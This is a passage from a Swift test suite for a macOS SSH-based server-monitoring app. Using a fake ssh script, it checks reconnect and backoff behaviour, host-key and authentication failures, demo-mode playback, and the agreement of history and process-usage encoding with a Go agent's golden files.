        (connection, states) = run("steady", seconds: 3) { c, _ in c.state == .live }
        for _ in 0..<5 {
            connection.restart()
            RunLoop.main.run(until: Date().addingTimeInterval(0.05))
        }
        let settle = Date().addingTimeInterval(8)
        while Date() < settle { RunLoop.main.run(until: Date().addingTimeInterval(0.1)) }
        // Only this process's children: another check running at the same
        // time has fake streams of its own.
        let running = Run.sync("/usr/bin/pgrep", ["-P", String(getpid()), "-f", "fake-ssh.sh"]).stdout
            .split(separator: "\n").count
        check(connection.state == .live && running == 1,
              "rapid restarts leave one live stream (\(running) running, \(connection.state))")
        connection.stop()
        RunLoop.main.run(until: Date().addingTimeInterval(3))

        // A removed key stops and asks for repair instead of hammering the server.
        (connection, states) = run("refused", seconds: 6) { c, _ in
            if case .attention = c.state { return true } else { return false }
        }
        if case .attention(.authenticationFailed) = connection.state {
            check(true, "a refused key stops and asks for repair")
        } else {
            check(false, "a refused key stops and asks for repair (\(states))")
        }
        // Not even a burst of network changes tries it again: that is for
        // wake and Retry Now.
        for _ in 0..<10 { connection.networkChanged() }
        RunLoop.main.run(until: Date().addingTimeInterval(2))
        check(attempts("refused") == 1, "network changes leave a refused key alone (\(attempts("refused")) attempts)")
        connection.stop()

        // A server down for a while is tried at once when the network
        // changes, but not again for every change that follows.
        func isWaiting(_ state: ServerConnection.State) -> Bool {
            if case .waiting = state { return true } else { return false }
        }
        (connection, states) = run("down-then-up", seconds: 5) { _, seen in seen.contains("waiting") }
        connection.networkChanged()
        let retriedAtOnce = connection.state == .connecting
        let failedAgain = Date().addingTimeInterval(5)
        while Date() < failedAgain && !isWaiting(connection.state) { RunLoop.main.run(until: Date().addingTimeInterval(0.05)) }
        for _ in 0..<5 { connection.networkChanged() }
        check(retriedAtOnce && isWaiting(connection.state),
              "a burst of network changes retries a waiting server once (\(retriedAtOnce), then \(connection.state))")
        connection.stop()

        // A login that prints noise before the agent starts, then a drop:
        // an ordinary reconnect, not "the agent is missing".
        (connection, states) = run("noisy-drop", seconds: 12) { c, seen in seen.contains("waiting") && c.state == .live }
        check(connection.state == .live && !states.contains { $0.hasPrefix("attention") } && reasons == ["The connection dropped."],
              "shell startup noise doesn't turn a drop into a problem (\(states.joined(separator: " → ")); \(reasons))")
        connection.stop()

        // An agent that dies right after its first sample backs off like
        // any other failure instead of being restarted every second.
        (connection, states) = run("one-sample-crash", seconds: 15) { _, _ in false }
        check(attempts("one-sample-crash") <= 5, "an agent that keeps dying is retried with backoff (\(attempts("one-sample-crash")) attempts in 15 s)")
        connection.stop()

        // An agent too old to understand stops for good, without a retry.
        (connection, states) = run("old-protocol", seconds: 8) { _, _ in false }
        check(connection.state == .attention(.incompatibleAgent("0.0.1")) && attempts("old-protocol") == 1,
              "an agent with an older protocol stops and stays stopped (\(states.joined(separator: " → ")), \(attempts("old-protocol")) attempt)")
        connection.stop()

        // A notice from one session is gone once the next one doesn't send it.
        var noticed = false
        (connection, states) = run("notice-then-fixed", seconds: 12) { c, seen in
            if !c.notices.isEmpty { noticed = true }
            return noticed && seen.contains("waiting") && c.state == .live
        }
        check(noticed && connection.notices.isEmpty, "a notice the agent stopped sending goes away (\(connection.notices))")
        connection.stop()

        // A restart while ssh -G is still answering launches the new target,
        // never the old one.
        let launches = FileManager.default.temporaryDirectory.appendingPathComponent("fake-ssh-launches-\(getpid())")
        try? FileManager.default.removeItem(at: launches)
        try? FileManager.default.removeItem(at: counter("moving"))
        setenv("FAKE_SSH_SCENARIO", "steady", 1)
        setenv("FAKE_SSH_COUNTER", counter("moving").path, 1)
        setenv("FAKE_SSH_LOG", launches.path, 1)
        setenv("FAKE_SSH_G_DELAY", "1", 1)
        let moving = ServerConnection(server: Server(name: "moving", host: "old-host"))
        moving.start()
        RunLoop.main.run(until: Date().addingTimeInterval(0.3))
        var moved = moving.server
        moved.host = "new-host"
        moving.update(moved)
        let movingDeadline = Date().addingTimeInterval(8)
        while Date() < movingDeadline && moving.state != .live { RunLoop.main.run(until: Date().addingTimeInterval(0.1)) }
        moving.stop()
        unsetenv("FAKE_SSH_G_DELAY")
        unsetenv("FAKE_SSH_LOG")
        let launched = ((try? String(contentsOf: launches, encoding: .utf8)) ?? "").split(separator: "\n").filter { !$0.contains("-G") }
        check(launched.count == 1 && launched[0].hasSuffix("-- new-host stream"),
              "a restart during ssh -G launches only the new target (\(launched.map { $0.split(separator: " ").suffix(2).joined(separator: " ") }))")
        try? FileManager.default.removeItem(at: launches)
        RunLoop.main.run(until: Date().addingTimeInterval(2))

        // A changed host key stops for good: no retry, ever.
        (connection, states) = run("host-key", seconds: 4) { _, _ in false }
        check(connection.state == .attention(.hostKeyChanged), "a changed host key asks for the user")
        check(attempts("host-key") == 1, "and isn't hammered (\(attempts("host-key")) attempt)")
        // ssh checks the key before it logs in, so looking again is safe,
        // and on another network the right machine may answer.
        connection.networkChanged()
        check(connection.state == .connecting, "a network change checks it again")
        connection.stop()

        // Demo mode: the recordings play through the same session and
        // connection code, the switched-off server waits like a real one, and
        // nothing ever runs ssh.
        Demo.isActive = true
        Demo.recordingsDirectory = URL(fileURLWithPath: "RexBoingRemote/Demo/Recordings")
        Replay.speed = 4
        let demoCounter = FileManager.default.temporaryDirectory.appendingPathComponent("fake-ssh-demo-\(getpid())")
        try? FileManager.default.removeItem(at: demoCounter)
        setenv("FAKE_SSH_SCENARIO", "steady", 1)
        setenv("FAKE_SSH_COUNTER", demoCounter.path, 1)
        let demo = Demo.machines.map { (agent: $0.agent, connection: ServerConnection(server: $0.server)) }
        demo.forEach { $0.connection.start() }
        func demoSettled() -> Bool {
            demo.allSatisfy { machine in
                switch machine.agent {
                case .recording: return machine.connection.state == .live && machine.connection.history.cpu.count >= 10
                case .unreachable: if case .waiting = machine.connection.state { return true } else { return false }
                }
            }
        }
        var deadline = Date().addingTimeInterval(20)
        while Date() < deadline && !demoSettled() { RunLoop.main.run(until: Date().addingTimeInterval(0.1)) }
        for machine in demo {
            let connection = machine.connection
            switch machine.agent {
            case .recording(let name):
                check(connection.state == .live && connection.history.cpu.count >= 10 && connection.hello?.host?.hostname != nil,
                      "demo \(name) plays (\(connection.history.cpu.count) samples, \(connection.state))")
            case .unreachable:
                if case .waiting(_, let reason) = connection.state {
                    check(reason == "The server isn't answering." && connection.hello == nil,
                          "the switched-off demo server waits to retry (\(reason))")
                } else {
                    check(false, "the switched-off demo server waits to retry (\(connection.state))")
                }
            }
        }
        // An open dashboard asks for everything, and the process table comes.
        let dashboard = demo[0].connection
        var popoverDashboard: ViewerLease? = dashboard.addViewer()
        var windowDashboard: ViewerLease? = dashboard.addViewer()
        deadline = Date().addingTimeInterval(8)
        while Date() < deadline && dashboard.processHistory.samples.count < 2 {
            RunLoop.main.run(until: Date().addingTimeInterval(0.1))
        }
        check(dashboard.processHistory.samples.count >= 2,
              "a demo dashboard gets the process table (\(dashboard.processHistory.samples.count) tables)")
        // The popover closing leaves the window's dashboard at full detail;
        // the last one going takes it back to vitals.
        popoverDashboard = nil
        let tablesBefore = dashboard.processHistory.samples.count
        RunLoop.main.run(until: Date().addingTimeInterval(2))
        check(dashboard.demand == .full && dashboard.processHistory.samples.count > tablesBefore,
              "one of two dashboards closing keeps the other's process table coming")
        windowDashboard = nil
        check(dashboard.demand == .vitals && popoverDashboard == nil && windowDashboard == nil,
              "and the last one closing goes back to vitals")
        demo.forEach { $0.connection.stop() }
        RunLoop.main.run(until: Date().addingTimeInterval(1))
        check(!FileManager.default.fileExists(atPath: demoCounter.path), "demo mode never runs ssh")
        check(Run.sync(SSH.ssh, ["-V"]).status == 255, "and refuses to, whatever asks")

        // MARK: History

        // Back to real connections (the fake ssh) after the demo checks.
        Demo.isActive = false

        // The Go agent's encoder is pinned by agent/internal/history's
        // golden file. The Swift side must read it, and, fed the same
        // samples, must write the same thing: the macOS agent and the app
        // keep history by the same rules as the Go agent.
        let goldenURL = URL(fileURLWithPath: FileManager.default.currentDirectoryPath)
            .appendingPathComponent("agent/internal/history/testdata/history.json")
        if let golden = try? Data(contentsOf: goldenURL),
           let wire = try? JSONDecoder().decode(WireHistory.self, from: golden) {
            let base = Date(timeIntervalSince1970: 1_792_206_000)
            var loaded = HistoryRings(interval: 2, started: base)
            loaded.load(wire, now: base.addingTimeInterval(181))
            check(loaded.fine.points.count == 90 && loaded.medium.points.count == 5 && loaded.coarse.points.isEmpty,
                  "the Go agent's history decodes (\(loaded.fine.points.count) fine, \(loaded.medium.points.count) half-minute points)")
            check(loaded.fine.points[44][.read] == nil && loaded.fine.points[43][.read] == 5,
                  "a missing reading stays missing, not zero")
            check(loaded.processTables.first?.rows?.first?.name == "rsync", "its process table decodes")

            var swift = HistoryRings(interval: 2, started: base)
            for i in 1...90 {
                var sample = WireSample()
                sample.t = Int64(base.timeIntervalSince1970 * 1000) + Int64(i) * 2000
                sample.interval = 2
                sample.resync = false
                let cpu = Double(i % 20) / 20
                var cpuWire = WireCPU()
                cpuWire.total = cpu
                cpuWire.user = cpu * 0.75
                cpuWire.system = cpu * 0.25
                sample.cpu = cpuWire
                var memory = WireMemory()
                memory.total = 1000
                memory.used = 250
                var swap = WireSwap()
                swap.total = 400
                swap.used = 100
                memory.swap = swap
                sample.memory = memory
                var gpu = WireGPU()
                gpu.utilization = 0.125
                sample.gpus = [gpu]
                var thermal = WireThermal()
                thermal.cpuCelsius = 50 + Double(i % 5)
                thermal.gpuCelsius = 45
                sample.thermal = thermal
                var power = WirePower()
                power.packageWatts = 12.5
                sample.power = power
                var network = WireNetwork()
                network.rx = 1000
                network.tx = 10
                sample.network = network
                if i != 45 {
                    var disk = WireDisk()
                    disk.read = 5
                    disk.write = 7
                    sample.disk = disk
                }
                swift.add(sample)
            }
            var table = WireProcesses()
            table.count = 200
            table.sampledAt = Int64(base.timeIntervalSince1970 * 1000) + 100_000
            table.interval = 15
            var rsync = WireProcessRow()
            rsync.pid = 7; rsync.name = "rsync"; rsync.user = "alex"; rsync.cmd = "rsync -a /srv /backup"
            rsync.cpu = 80.5; rsync.memory = 5_000_000
            var postgres = WireProcessRow()
            postgres.pid = 9; postgres.name = "postgres"; postgres.user = "postgres"; postgres.cpu = 2; postgres.memory = 900_000_000
            table.rows = [rsync, postgres]
            swift.add(processes: table)
            let mine = try? JSONSerialization.jsonObject(with: swift.encoded()) as? NSDictionary
            let theirs = try? JSONSerialization.jsonObject(with: golden) as? NSDictionary
            check(mine != nil && mine == theirs, "the Swift rings write what the Go agent writes for the same samples")
            if mine != theirs, let mine {
                print(String(decoding: try! JSONSerialization.data(withJSONObject: mine, options: [.sortedKeys]), as: UTF8.self))
            }

            // An agent's record replaces the app's over the time it covers,
            // and leaves the app's own points outside it alone.
            var app = HistoryRings(interval: 1, started: base)
            for i in 1...300 {
                var point = HistoryPoint(t: Int64(base.timeIntervalSince1970 * 1000) + Int64(i) * 1000)
                point[.cpu] = 0.9
                app.add(point)
            }
            var agent = HistoryRings(interval: 2, started: base)
            for i in 50...100 {
                var point = HistoryPoint(t: Int64(base.timeIntervalSince1970 * 1000) + Int64(i) * 2000)
                point[.cpu] = 0.1
                agent.add(point)
            }
            app.merge(agent.wire(), now: base.addingTimeInterval(301))
            let low = app.fine.points.filter { $0[.cpu] == 0.1 }.count
            let ordered = zip(app.fine.points, app.fine.points.dropFirst()).allSatisfy { $0.t < $1.t }
            check(low == 51 && app.fine.points.count == 99 + 51 + 100 && ordered,
                  "a background agent's points replace the app's where they overlap (\(low) of \(app.fine.points.count))")

            // A serve that restarts mid-window, and is down while one closes,
            // keeps the same rings as one that ran on with the same samples.
            let baseMS = Int64(base.timeIntervalSince1970 * 1000)
            func sample(_ i: Int) -> HistoryPoint {
                var point = HistoryPoint(t: baseMS + Int64(i) * 2000)
                point[.cpu] = Double(i % 7) / 7
                point[.memory] = 0.5
                return point
            }
            var ranOn = HistoryRings(interval: 2, started: base)
            var restarted = HistoryRings(interval: 2, started: base)
            for i in 1...113 {
                ranOn.add(sample(i))
                restarted.add(sample(i))
            }
            let savedRings = restarted.wire()
            restarted = HistoryRings(interval: 2, started: base)
            restarted.load(savedRings, now: base.addingTimeInterval(280))
            for i in 140...200 {
                ranOn.add(sample(i))
                restarted.add(sample(i))
            }
            // Compared as JSON values, as the golden check does: JSONEncoder
            // promises no key order, and two encodings of equal rings can
            // list their keys differently.
            func json(_ rings: HistoryRings) -> NSDictionary? {
                try? JSONSerialization.jsonObject(with: rings.encoded()) as? NSDictionary
            }
            let sameRings = json(restarted).map { $0 == json(ranOn) } ?? false
            check(sameRings && restarted.medium.points.count == ranOn.medium.points.count,
                  "a restart mid-window keeps the windows it spans (\(restarted.medium.points.count) of \(ranOn.medium.points.count) half-minutes, "
                  + "\(restarted.coarse.points.count) of \(ranOn.coarse.points.count) five-minute points)")

            // A process reading that is not a number neither keeps a table
            // from being beaten nor stops the history from being written.
            var busy = HistoryRings(interval: 2, started: base)
            func processTable(at seconds: Int64, cpu: [Double], interval: Double = 15) -> WireProcesses {
                var table = WireProcesses()
                table.count = cpu.count
                table.sampledAt = baseMS + seconds * 1000
                table.interval = interval
                table.rows = cpu.enumerated().map { index, value in
                    var row = WireProcessRow()
                    row.pid = Int32(index + 1)
                    row.name = "p\(index + 1)"
                    row.cpu = value
                    row.memory = 1000
                    return row
                }
                return table
            }
            busy.add(processes: processTable(at: 10, cpu: [.nan, 20]))
            busy.add(processes: processTable(at: 20, cpu: [70, 10]))
            busy.add(processes: processTable(at: 30, cpu: [99], interval: .infinity))
            busy.add(processes: processTable(at: 40, cpu: [99], interval: .nan))
            busy.add(processes: processTable(at: 1000, cpu: [.infinity, 5]))
            let busyWire = try? JSONDecoder().decode(WireHistory.self, from: busy.encoded())
            let keptTables = busyWire?.processes ?? []
            check(keptTables.count == 2 && keptTables.first?.sampledAt == baseMS + 20_000
                  && keptTables.allSatisfy { ($0.rows ?? []).allSatisfy { $0.cpu?.isFinite == true } },
                  "a NaN or infinite process reading is kept as 0, and tables still compete and are written "
                  + "(\(keptTables.map { ($0.sampledAt ?? 0) - baseMS }))")

            // The half-minute and five minutes the app had open when it went
            // away must not cut the agent's record short when they close.
            var resumed = HistoryRings(interval: 2, started: base)
            for i in 0...5 {
                var point = HistoryPoint(t: Int64(base.timeIntervalSince1970 * 1000) + Int64(i) * 2000)
                point[.cpu] = 0.9
                resumed.add(point)
            }
            var kept = HistoryRings(interval: 2, started: base)
            for i in 0...3600 {
                var point = HistoryPoint(t: Int64(base.timeIntervalSince1970 * 1000) + Int64(i) * 2000)
                point[.cpu] = 0.2
                kept.add(point)
            }
            resumed.merge(kept.wire(), now: base.addingTimeInterval(7200))
            let merged = (resumed.medium.points, resumed.coarse.points)
            var next = HistoryPoint(t: Int64(base.timeIntervalSince1970 * 1000) + 7_201_000)
            next[.cpu] = 0.5
            resumed.add(next)
            // All of the agent's points, then the window it still had open,
            // closed by this sample.
            let windowEnd = Int64(base.timeIntervalSince1970 * 1000) + 7_200_000
            check(merged.0.count >= 239 && Array(resumed.medium.points.prefix(merged.0.count)) == merged.0
                  && Array(resumed.coarse.points.prefix(merged.1.count)) == merged.1
                  && resumed.medium.points.last?.t == windowEnd && resumed.coarse.points.last?.t == windowEnd,
                  "the first sample after an agent's record keeps all of it (\(resumed.medium.points.count) half-minutes after "
                  + "\(merged.0.count), \(resumed.coarse.points.count) five-minute points after \(merged.1.count))")

            // What processes used over each quarter hour: the macOS agent
            // works it out by the same rules, and to the same numbers, as
            // the Go agent's golden usage.
            var usageRings = HistoryRings(interval: 2, started: base)
            usageRings.tracksUsage = true
            usageRings.setKeepDays(7, now: base)
            func usageRow(_ pid: Int32, _ name: String, _ user: String, cpu: Double, memory: UInt64, start: UInt64? = nil,
                          cmd: String? = nil, read: Double? = nil, write: Double? = nil, gpu: Double? = nil) -> WireProcessRow {
                var row = WireProcessRow()
                row.pid = pid; row.name = name; row.user = user; row.cpu = cpu; row.memory = memory
                row.start = start; row.cmd = cmd; row.diskRead = read; row.diskWrite = write; row.gpu = gpu
                return row
            }
            let scans: [[WireProcessRow]] = [
                [usageRow(7, "rsync", "alex", cpu: 80.5, memory: 5_000_000, start: 1_792_000_000_000_000, cmd: "rsync -a /srv /backup",
                          read: 4e6, write: 1e6),
                 usageRow(9, "postgres", "postgres", cpu: 2, memory: 900_000_000),
                 usageRow(11, "ffmpeg", "alex", cpu: 390, memory: 300_000_000, gpu: 40)],
                [usageRow(7, "rsync", "alex", cpu: 60, memory: 6_000_000, start: 1_792_000_000_000_000, cmd: "rsync -a /srv /backup",
                          read: 2e6),
                 usageRow(9, "postgres", "postgres", cpu: 4, memory: 910_000_000, write: 3e5)],
                [usageRow(9, "postgres", "postgres", cpu: 1, memory: 900_000_000),
                 usageRow(12, "sh", "alex", cpu: 0, memory: 0, cmd: "sh -c true")],
                [usageRow(9, "postgres", "postgres", cpu: 3, memory: 900_000_000)],
            ]
            for (index, rows) in scans.enumerated() {
                var table = WireProcesses()
                table.count = 200
                table.sampledAt = Int64(base.timeIntervalSince1970 * 1000) + (index == 3 ? 960_000 : Int64(100 + index * 15) * 1000)
                table.interval = 15
                table.rows = rows
                usageRings.add(processes: table)
            }
            let usageURL = goldenURL.deletingLastPathComponent().appendingPathComponent("usage.json")
            let exported = try? JSONSerialization.jsonObject(with: usageRings.exported()) as? NSDictionary
            let goldenUsage = (try? Data(contentsOf: usageURL)).flatMap { try? JSONSerialization.jsonObject(with: $0) as? NSArray }
            let mineUsage = exported?["usage"] as? NSArray
            check(goldenUsage != nil && mineUsage == goldenUsage && exported?["keepDays"] as? Int == 7,
                  "the Swift rings work out per-process usage as the Go agent does")
            if mineUsage != goldenUsage, let mineUsage {
                print(String(decoding: try! JSONSerialization.data(withJSONObject: mineUsage, options: [.sortedKeys]), as: UTF8.self))
            }
            // Usage survives a restart mid-window; the app is sent none.
            var reloaded = HistoryRings(interval: 2, started: base)
            reloaded.tracksUsage = true
            reloaded.setKeepDays(7, now: base)
            if let wire = try? JSONDecoder().decode(WireHistory.self, from: usageRings.exported()) {
                reloaded.load(wire, now: base.addingTimeInterval(970))
            }
            let reloadedUsage = (try? JSONSerialization.jsonObject(with: reloaded.exported()) as? NSDictionary)?["usage"] as? NSArray
            let appWire = try? JSONSerialization.jsonObject(with: usageRings.encoded()) as? NSDictionary
            check(reloadedUsage == mineUsage && appWire?["usage"] == nil && appWire?["keepDays"] == nil,
                  "usage loads back, open window included, and stays out of what the app is sent")

            // A long retention keeps more than the app is sent: the app
            // still gets 48 hours of vitals and 24 of process tables.
            var long = HistoryRings(interval: 60, started: base)
            long.tracksUsage = true
            long.setKeepDays(7, now: base)
            for minute in 1...(4 * 24 * 60) {
                var point = HistoryPoint(t: Int64(base.timeIntervalSince1970 * 1000) + Int64(minute) * 60_000)
                point[.cpu] = 0.3
                long.add(point)
                if minute % 15 == 0 {
                    var table = WireProcesses()
                    table.count = 1
                    table.sampledAt = point.t
                    table.interval = 15
                    table.rows = [usageRow(9, "postgres", "postgres", cpu: 3, memory: 900)]
                    long.add(processes: table)
                }
            }
            let lastMS = Int64(base.timeIntervalSince1970 * 1000) + 4 * 24 * 3_600_000
            let sent = try? JSONDecoder().decode(WireHistory.self, from: long.encoded())
            let sentCoarse = sent?.tiers?.last?.t ?? []
            let sentTables = sent?.processes ?? []
            check(lastMS - (long.coarse.points.first?.t ?? lastMS) > 90 * 3_600_000
                  && lastMS - (sentCoarse.first ?? 0) <= 48 * 3_600_000
                  && lastMS - (sentTables.first?.sampledAt ?? 0) <= 24 * 3_600_000 && long.usage.count > 380,
                  "seven days are kept, and the app is sent 48 hours (\(long.coarse.points.count) five-minute points kept, "
                  + "\(sentCoarse.count) sent; \(long.processTables.count) tables kept, \(sentTables.count) sent)")
        } else {
            check(false, "agent/internal/history/testdata/history.json is readable")
        }

        // A stream that brings history fills the graphs at once.
        var rings = HistoryRings(interval: 2, started: Date().addingTimeInterval(-3600))
        let nowMS = Int64(Date().timeIntervalSince1970 * 1000)
        for i in stride(from: 1800, through: 1, by: -1) {
            var point = HistoryPoint(t: nowMS - Int64(i) * 2000)
            point[.cpu] = 0.4
            point[.memory] = 0.5
            rings.add(point)
        }
        var away = WireProcesses()
        away.count = 10
        away.sampledAt = nowMS - 20 * 60_000
        away.interval = 15
        var row = WireProcessRow()
        row.pid = 42; row.name = "backup"; row.cpu = 95; row.memory = 1 << 30
        away.rows = [row]
        rings.add(processes: away)
        let historyFile = FileManager.default.temporaryDirectory.appendingPathComponent("fake-history-\(getpid()).json")
        try? rings.encoded().write(to: historyFile)
        setenv("FAKE_SSH_HISTORY", historyFile.path, 1)
        (connection, states) = run("history", seconds: 10) { c, _ in c.snapshot != nil }
        check(connection.background != .unknown && connection.background != .absent, "a history line marks the background agent as running")
        // Everything the server's fine ring held, up to what the graphs'
        // buffer keeps: more than the five minutes a window's graphs plot,
        // and several times the popover's minute and a half.
        check(connection.history.cpu.count >= 300 && connection.history.cpu.count <= MetricsHistory.capacity,
              "the graphs start full (\(connection.history.cpu.count) points after the first sample)")
        check(connection.rings.medium.points.count >= 100, "the long record holds the server's (\(connection.rings.medium.points.count) half-minutes)")
        check(connection.awayProcesses.samples.first?.rows.first?.name == "backup", "the busiest processes while away are kept")
        connection.stop()

        (connection, states) = run("steady", seconds: 5) { c, _ in c.snapshot != nil }
        check(connection.background == .absent, "an agent without history is marked as such")
        connection.stop()

        // Two hours away, with the background agent keeping them: the
        // record survives the first live sample after it.
        var awayRings = HistoryRings(interval: 2, started: Date().addingTimeInterval(-7200))
        for i in stride(from: 3599, through: 1, by: -1) {
            var point = HistoryPoint(t: nowMS - Int64(i) * 2000)
            point[.cpu] = 0.3
            awayRings.add(point)
        }
        try? awayRings.encoded().write(to: historyFile)
        (connection, states) = run("history-after-drop", seconds: 15) { c, seen in
            seen.contains("waiting") && seen.last == "live"
        }
        check(connection.rings.medium.points.count >= 200 && connection.rings.coarse.points.count >= 20,
              "a reconnect after time away keeps the agent's record (\(connection.rings.medium.points.count) half-minutes, "
              + "\(connection.rings.coarse.points.count) five-minute points; \(states.joined(separator: " → ")))")
        connection.stop()
        try? FileManager.default.removeItem(at: historyFile)

        print(failures == 0 ? "All connection checks passed." : "\(failures) connection check(s) failed.")
        exit(failures == 0 ? 0 : 1)
    }
}
